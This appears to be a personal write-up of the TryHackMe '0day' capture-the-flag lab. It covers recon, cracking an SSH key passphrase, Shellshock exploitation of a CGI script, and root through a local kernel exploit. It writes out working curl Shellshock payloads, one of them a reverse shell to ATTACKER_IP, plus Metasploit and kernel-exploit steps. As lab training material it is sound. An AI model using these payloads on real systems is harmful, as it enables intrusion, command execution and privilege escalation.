[link](https://tryhackme.com/room/0day)


`sudo nmap -sS -p- 10.113.151.217`

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

`gobuster dir -u http://10.113.151.217 -w /usr/share/wordlists/dirb/common.txt -x js,php`


| Name       | Status                                                        | Size | Words | Lines |
|------------|----------------------------------------------------------------|---|---|---|
| admin      | (Status: 301) [Size: 313] [--> hxxp://10.113.151.217/admin/]   |   |   |   |
| backup     | (Status: 301) [Size: 314] [--> hxxp://10.113.151.217/backup/]  |   |   |   |
| cgi-bin    | (Status: 301) [Size: 317] [--> hxxp://10.113.151.217/cgi-bin/] |   |   |   |
| cgi-bin/   | (Status: 403) [Size: 289]                                      |   |   |   |
| robots.txt | (Status: 200) [Size: 38]                                       |   |   |   |
| secret     | (Status: 301) [Size: 314] [--> hxxp://10.113.151.217/secret/]  |   |   |   |
| uploads    | (Status: 301) [Size: 315] [--> hxxp://10.113.151.217/uploads/] |   |   |   |

admin and uploads were blank pages  
robots was a trap  
secret had a png of a turtle

I ran dirsearch (similar to gobuster) on all the directories but nothing came up

turtle analysis:
 - binwalk, steghide: found nothing
 - [aperisolve](https://www.aperisolve.com/): also nothing
 
/backup had an RSA private key

i first tried the key without a password to no avail, so I went to john

`ssh2john id_rsa > id_rsa.hash`  
`john id_rsa.hash`

basically instant: `letmein` (id_rsa) 

but we do not know user, so I tried everything I could think of + the about 3 usernames based on the page content

I also ran `arjun` to see if there were some hidden parameters, but no


welp, now we go hunt for software vulnerabilities

 `nmap -sC -sV -p22,80 10.113.151.217`

```bash
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 57:20:82:3c:62:aa:8f:42:23:c0:b8:93:99:6f:49:9c (DSA)
|   2048 4c:40:db:32:64:0d:11:0c:ef:4f:b8:5b:73:9b:c7:6b (RSA)
|   256 f7:6f:78:d5:83:52:a6:4d:da:21:3c:55:47:b7:2d:6d (ECDSA)
|_  256 a5:b4:f0:84:b6:a7:8d:eb:0a:9d:3e:74:37:33:65:16 (ED25519)
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-title: 0day
|_http-server-header: Apache/2.4.7 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

outdated, but not directly exploitable.

`nikto -h http://10.113.151.217`

apart from missing headers and some directories, nothing was found, BUT...

LESSON LEARNED: **READ CAREFULLY**. At the top of the nikto scan, which is usually skipped through, there was this:

`+ No CGI Directories found (use '-C all' to force check all possible dirs). CGI tests skipped.`

remember the gobuster scan? we saw **cgi-bin/** with a ***403 forbidden** code

but that does not mean it cannot be tested

`nikto -h 10.113.151.217 -Cgidirs /cgi-bin/`

```bash
+ [999100] /cgi-bin/test.cgi: Uncommon header(s) '93e4r0-cve-2014-6278' found, with contents: true.
+ [999947] /cgi-bin/test.cgi: Site appears vulnerable to the 'shellshock' vulnerability. See: https://nvd.nist.gov/vuln/detail/CVE-2014-6271
```

VERY important distinction, the classic nikto scan did NOT see this vulnerability

[some guys poC on github](https://github.com/J0hnTh3Kn1ght/CVE-2014-6271)

`curl -A "() { :;}; echo Content-Type: text/html; echo; /bin/cat /etc/passwd;" http://10.113.151.217/cgi-bin/test.cgi`

```bash
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
...
ryan:x:1000:1000:Ubuntu 14.04.1,,,:/home/ryan:/bin/bash
sshd:x:103:65534::/var/run/sshd:/usr/sbin/nologin
```

hooray, we have RCE, probably as www-data, but good starting point.


curl -A "() { :;}; echo Content-Type: text/html; echo; bash -i >& /dev/tcp/ATTACKER_IP/7777 0>&1" http://10.113.151.217/cgi-bin/test.cgi

did not work... we get /bin/bash: bash: No such file or directory


I tried all sorts of revshells and even the official writeups socat way, but did not work.

`msfconsole`

`search shellshock`

```bash
1   exploit/multi/http/apache_mod_cgi_bash_env_exec    2014-09-24       excellent  Yes    Apache mod_cgi Bash Environment Variable Code Injection (Shellshock)
```

we now set params and `set TARGETURI /cgi-bin/test.cgi`

good trick when using VPN, we can `set LHOST tun0`

meterpreter > `shell`  
Process 1192 created.  
Channel 1 created.  

`python3 -c 'import pty;pty.spawn("/bin/bash")'`  
www-data@ubuntu:/var$

finally. user flag is ours.

`find / -perm /4000 2>/dev/null` - nothing

I first brought over pspy64, which found basically nothing was running in 3 minutes.

then I went in with LinEnum.sh, which showed us kernel version is 3.13. so we will explore if the system is vulnerable first.

`cat /etc/*-release`

```bash
DISTRIB_ID=Ubuntu
DISTRIB_RELEASE=14.04
DISTRIB_CODENAME=trusty
DISTRIB_DESCRIPTION="Ubuntu 14.04.1 LTS"
NAME="Ubuntu"
VERSION="14.04.1 LTS, Trusty Tahr"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 14.04.1 LTS"
VERSION_ID="14.04"
HOME_URL="http://www.ubuntu.com/"
SUPPORT_URL="http://help.ubuntu.com/"
BUG_REPORT_URL="http://bugs.launchpad.net/ubuntu/"
```

`searchsploit Ubuntu 14.04 3.13`
we found an exploit:  
>Linux Kernel 3.13.0 < 3.19 (Ubuntu 12.04/14.04/14.10/1 | linux/local/37292.c

we copy it to our folder `searchsploit -m 37292`

now we give it to target and pwn it

`gcc 37292.c -o file ` - compile
`./file` - execute

```bash
# id
id
uid=0(root) gid=0(root) groups=0(root),33(www-data)
# 
```

lesgooo!!!!

---
rant:  
THM pointing system and "capability score" is incredibly bad   (cause it's based on question amount).  
How many questions I answer has ZERO impact on time spent/skill gained.... bruh
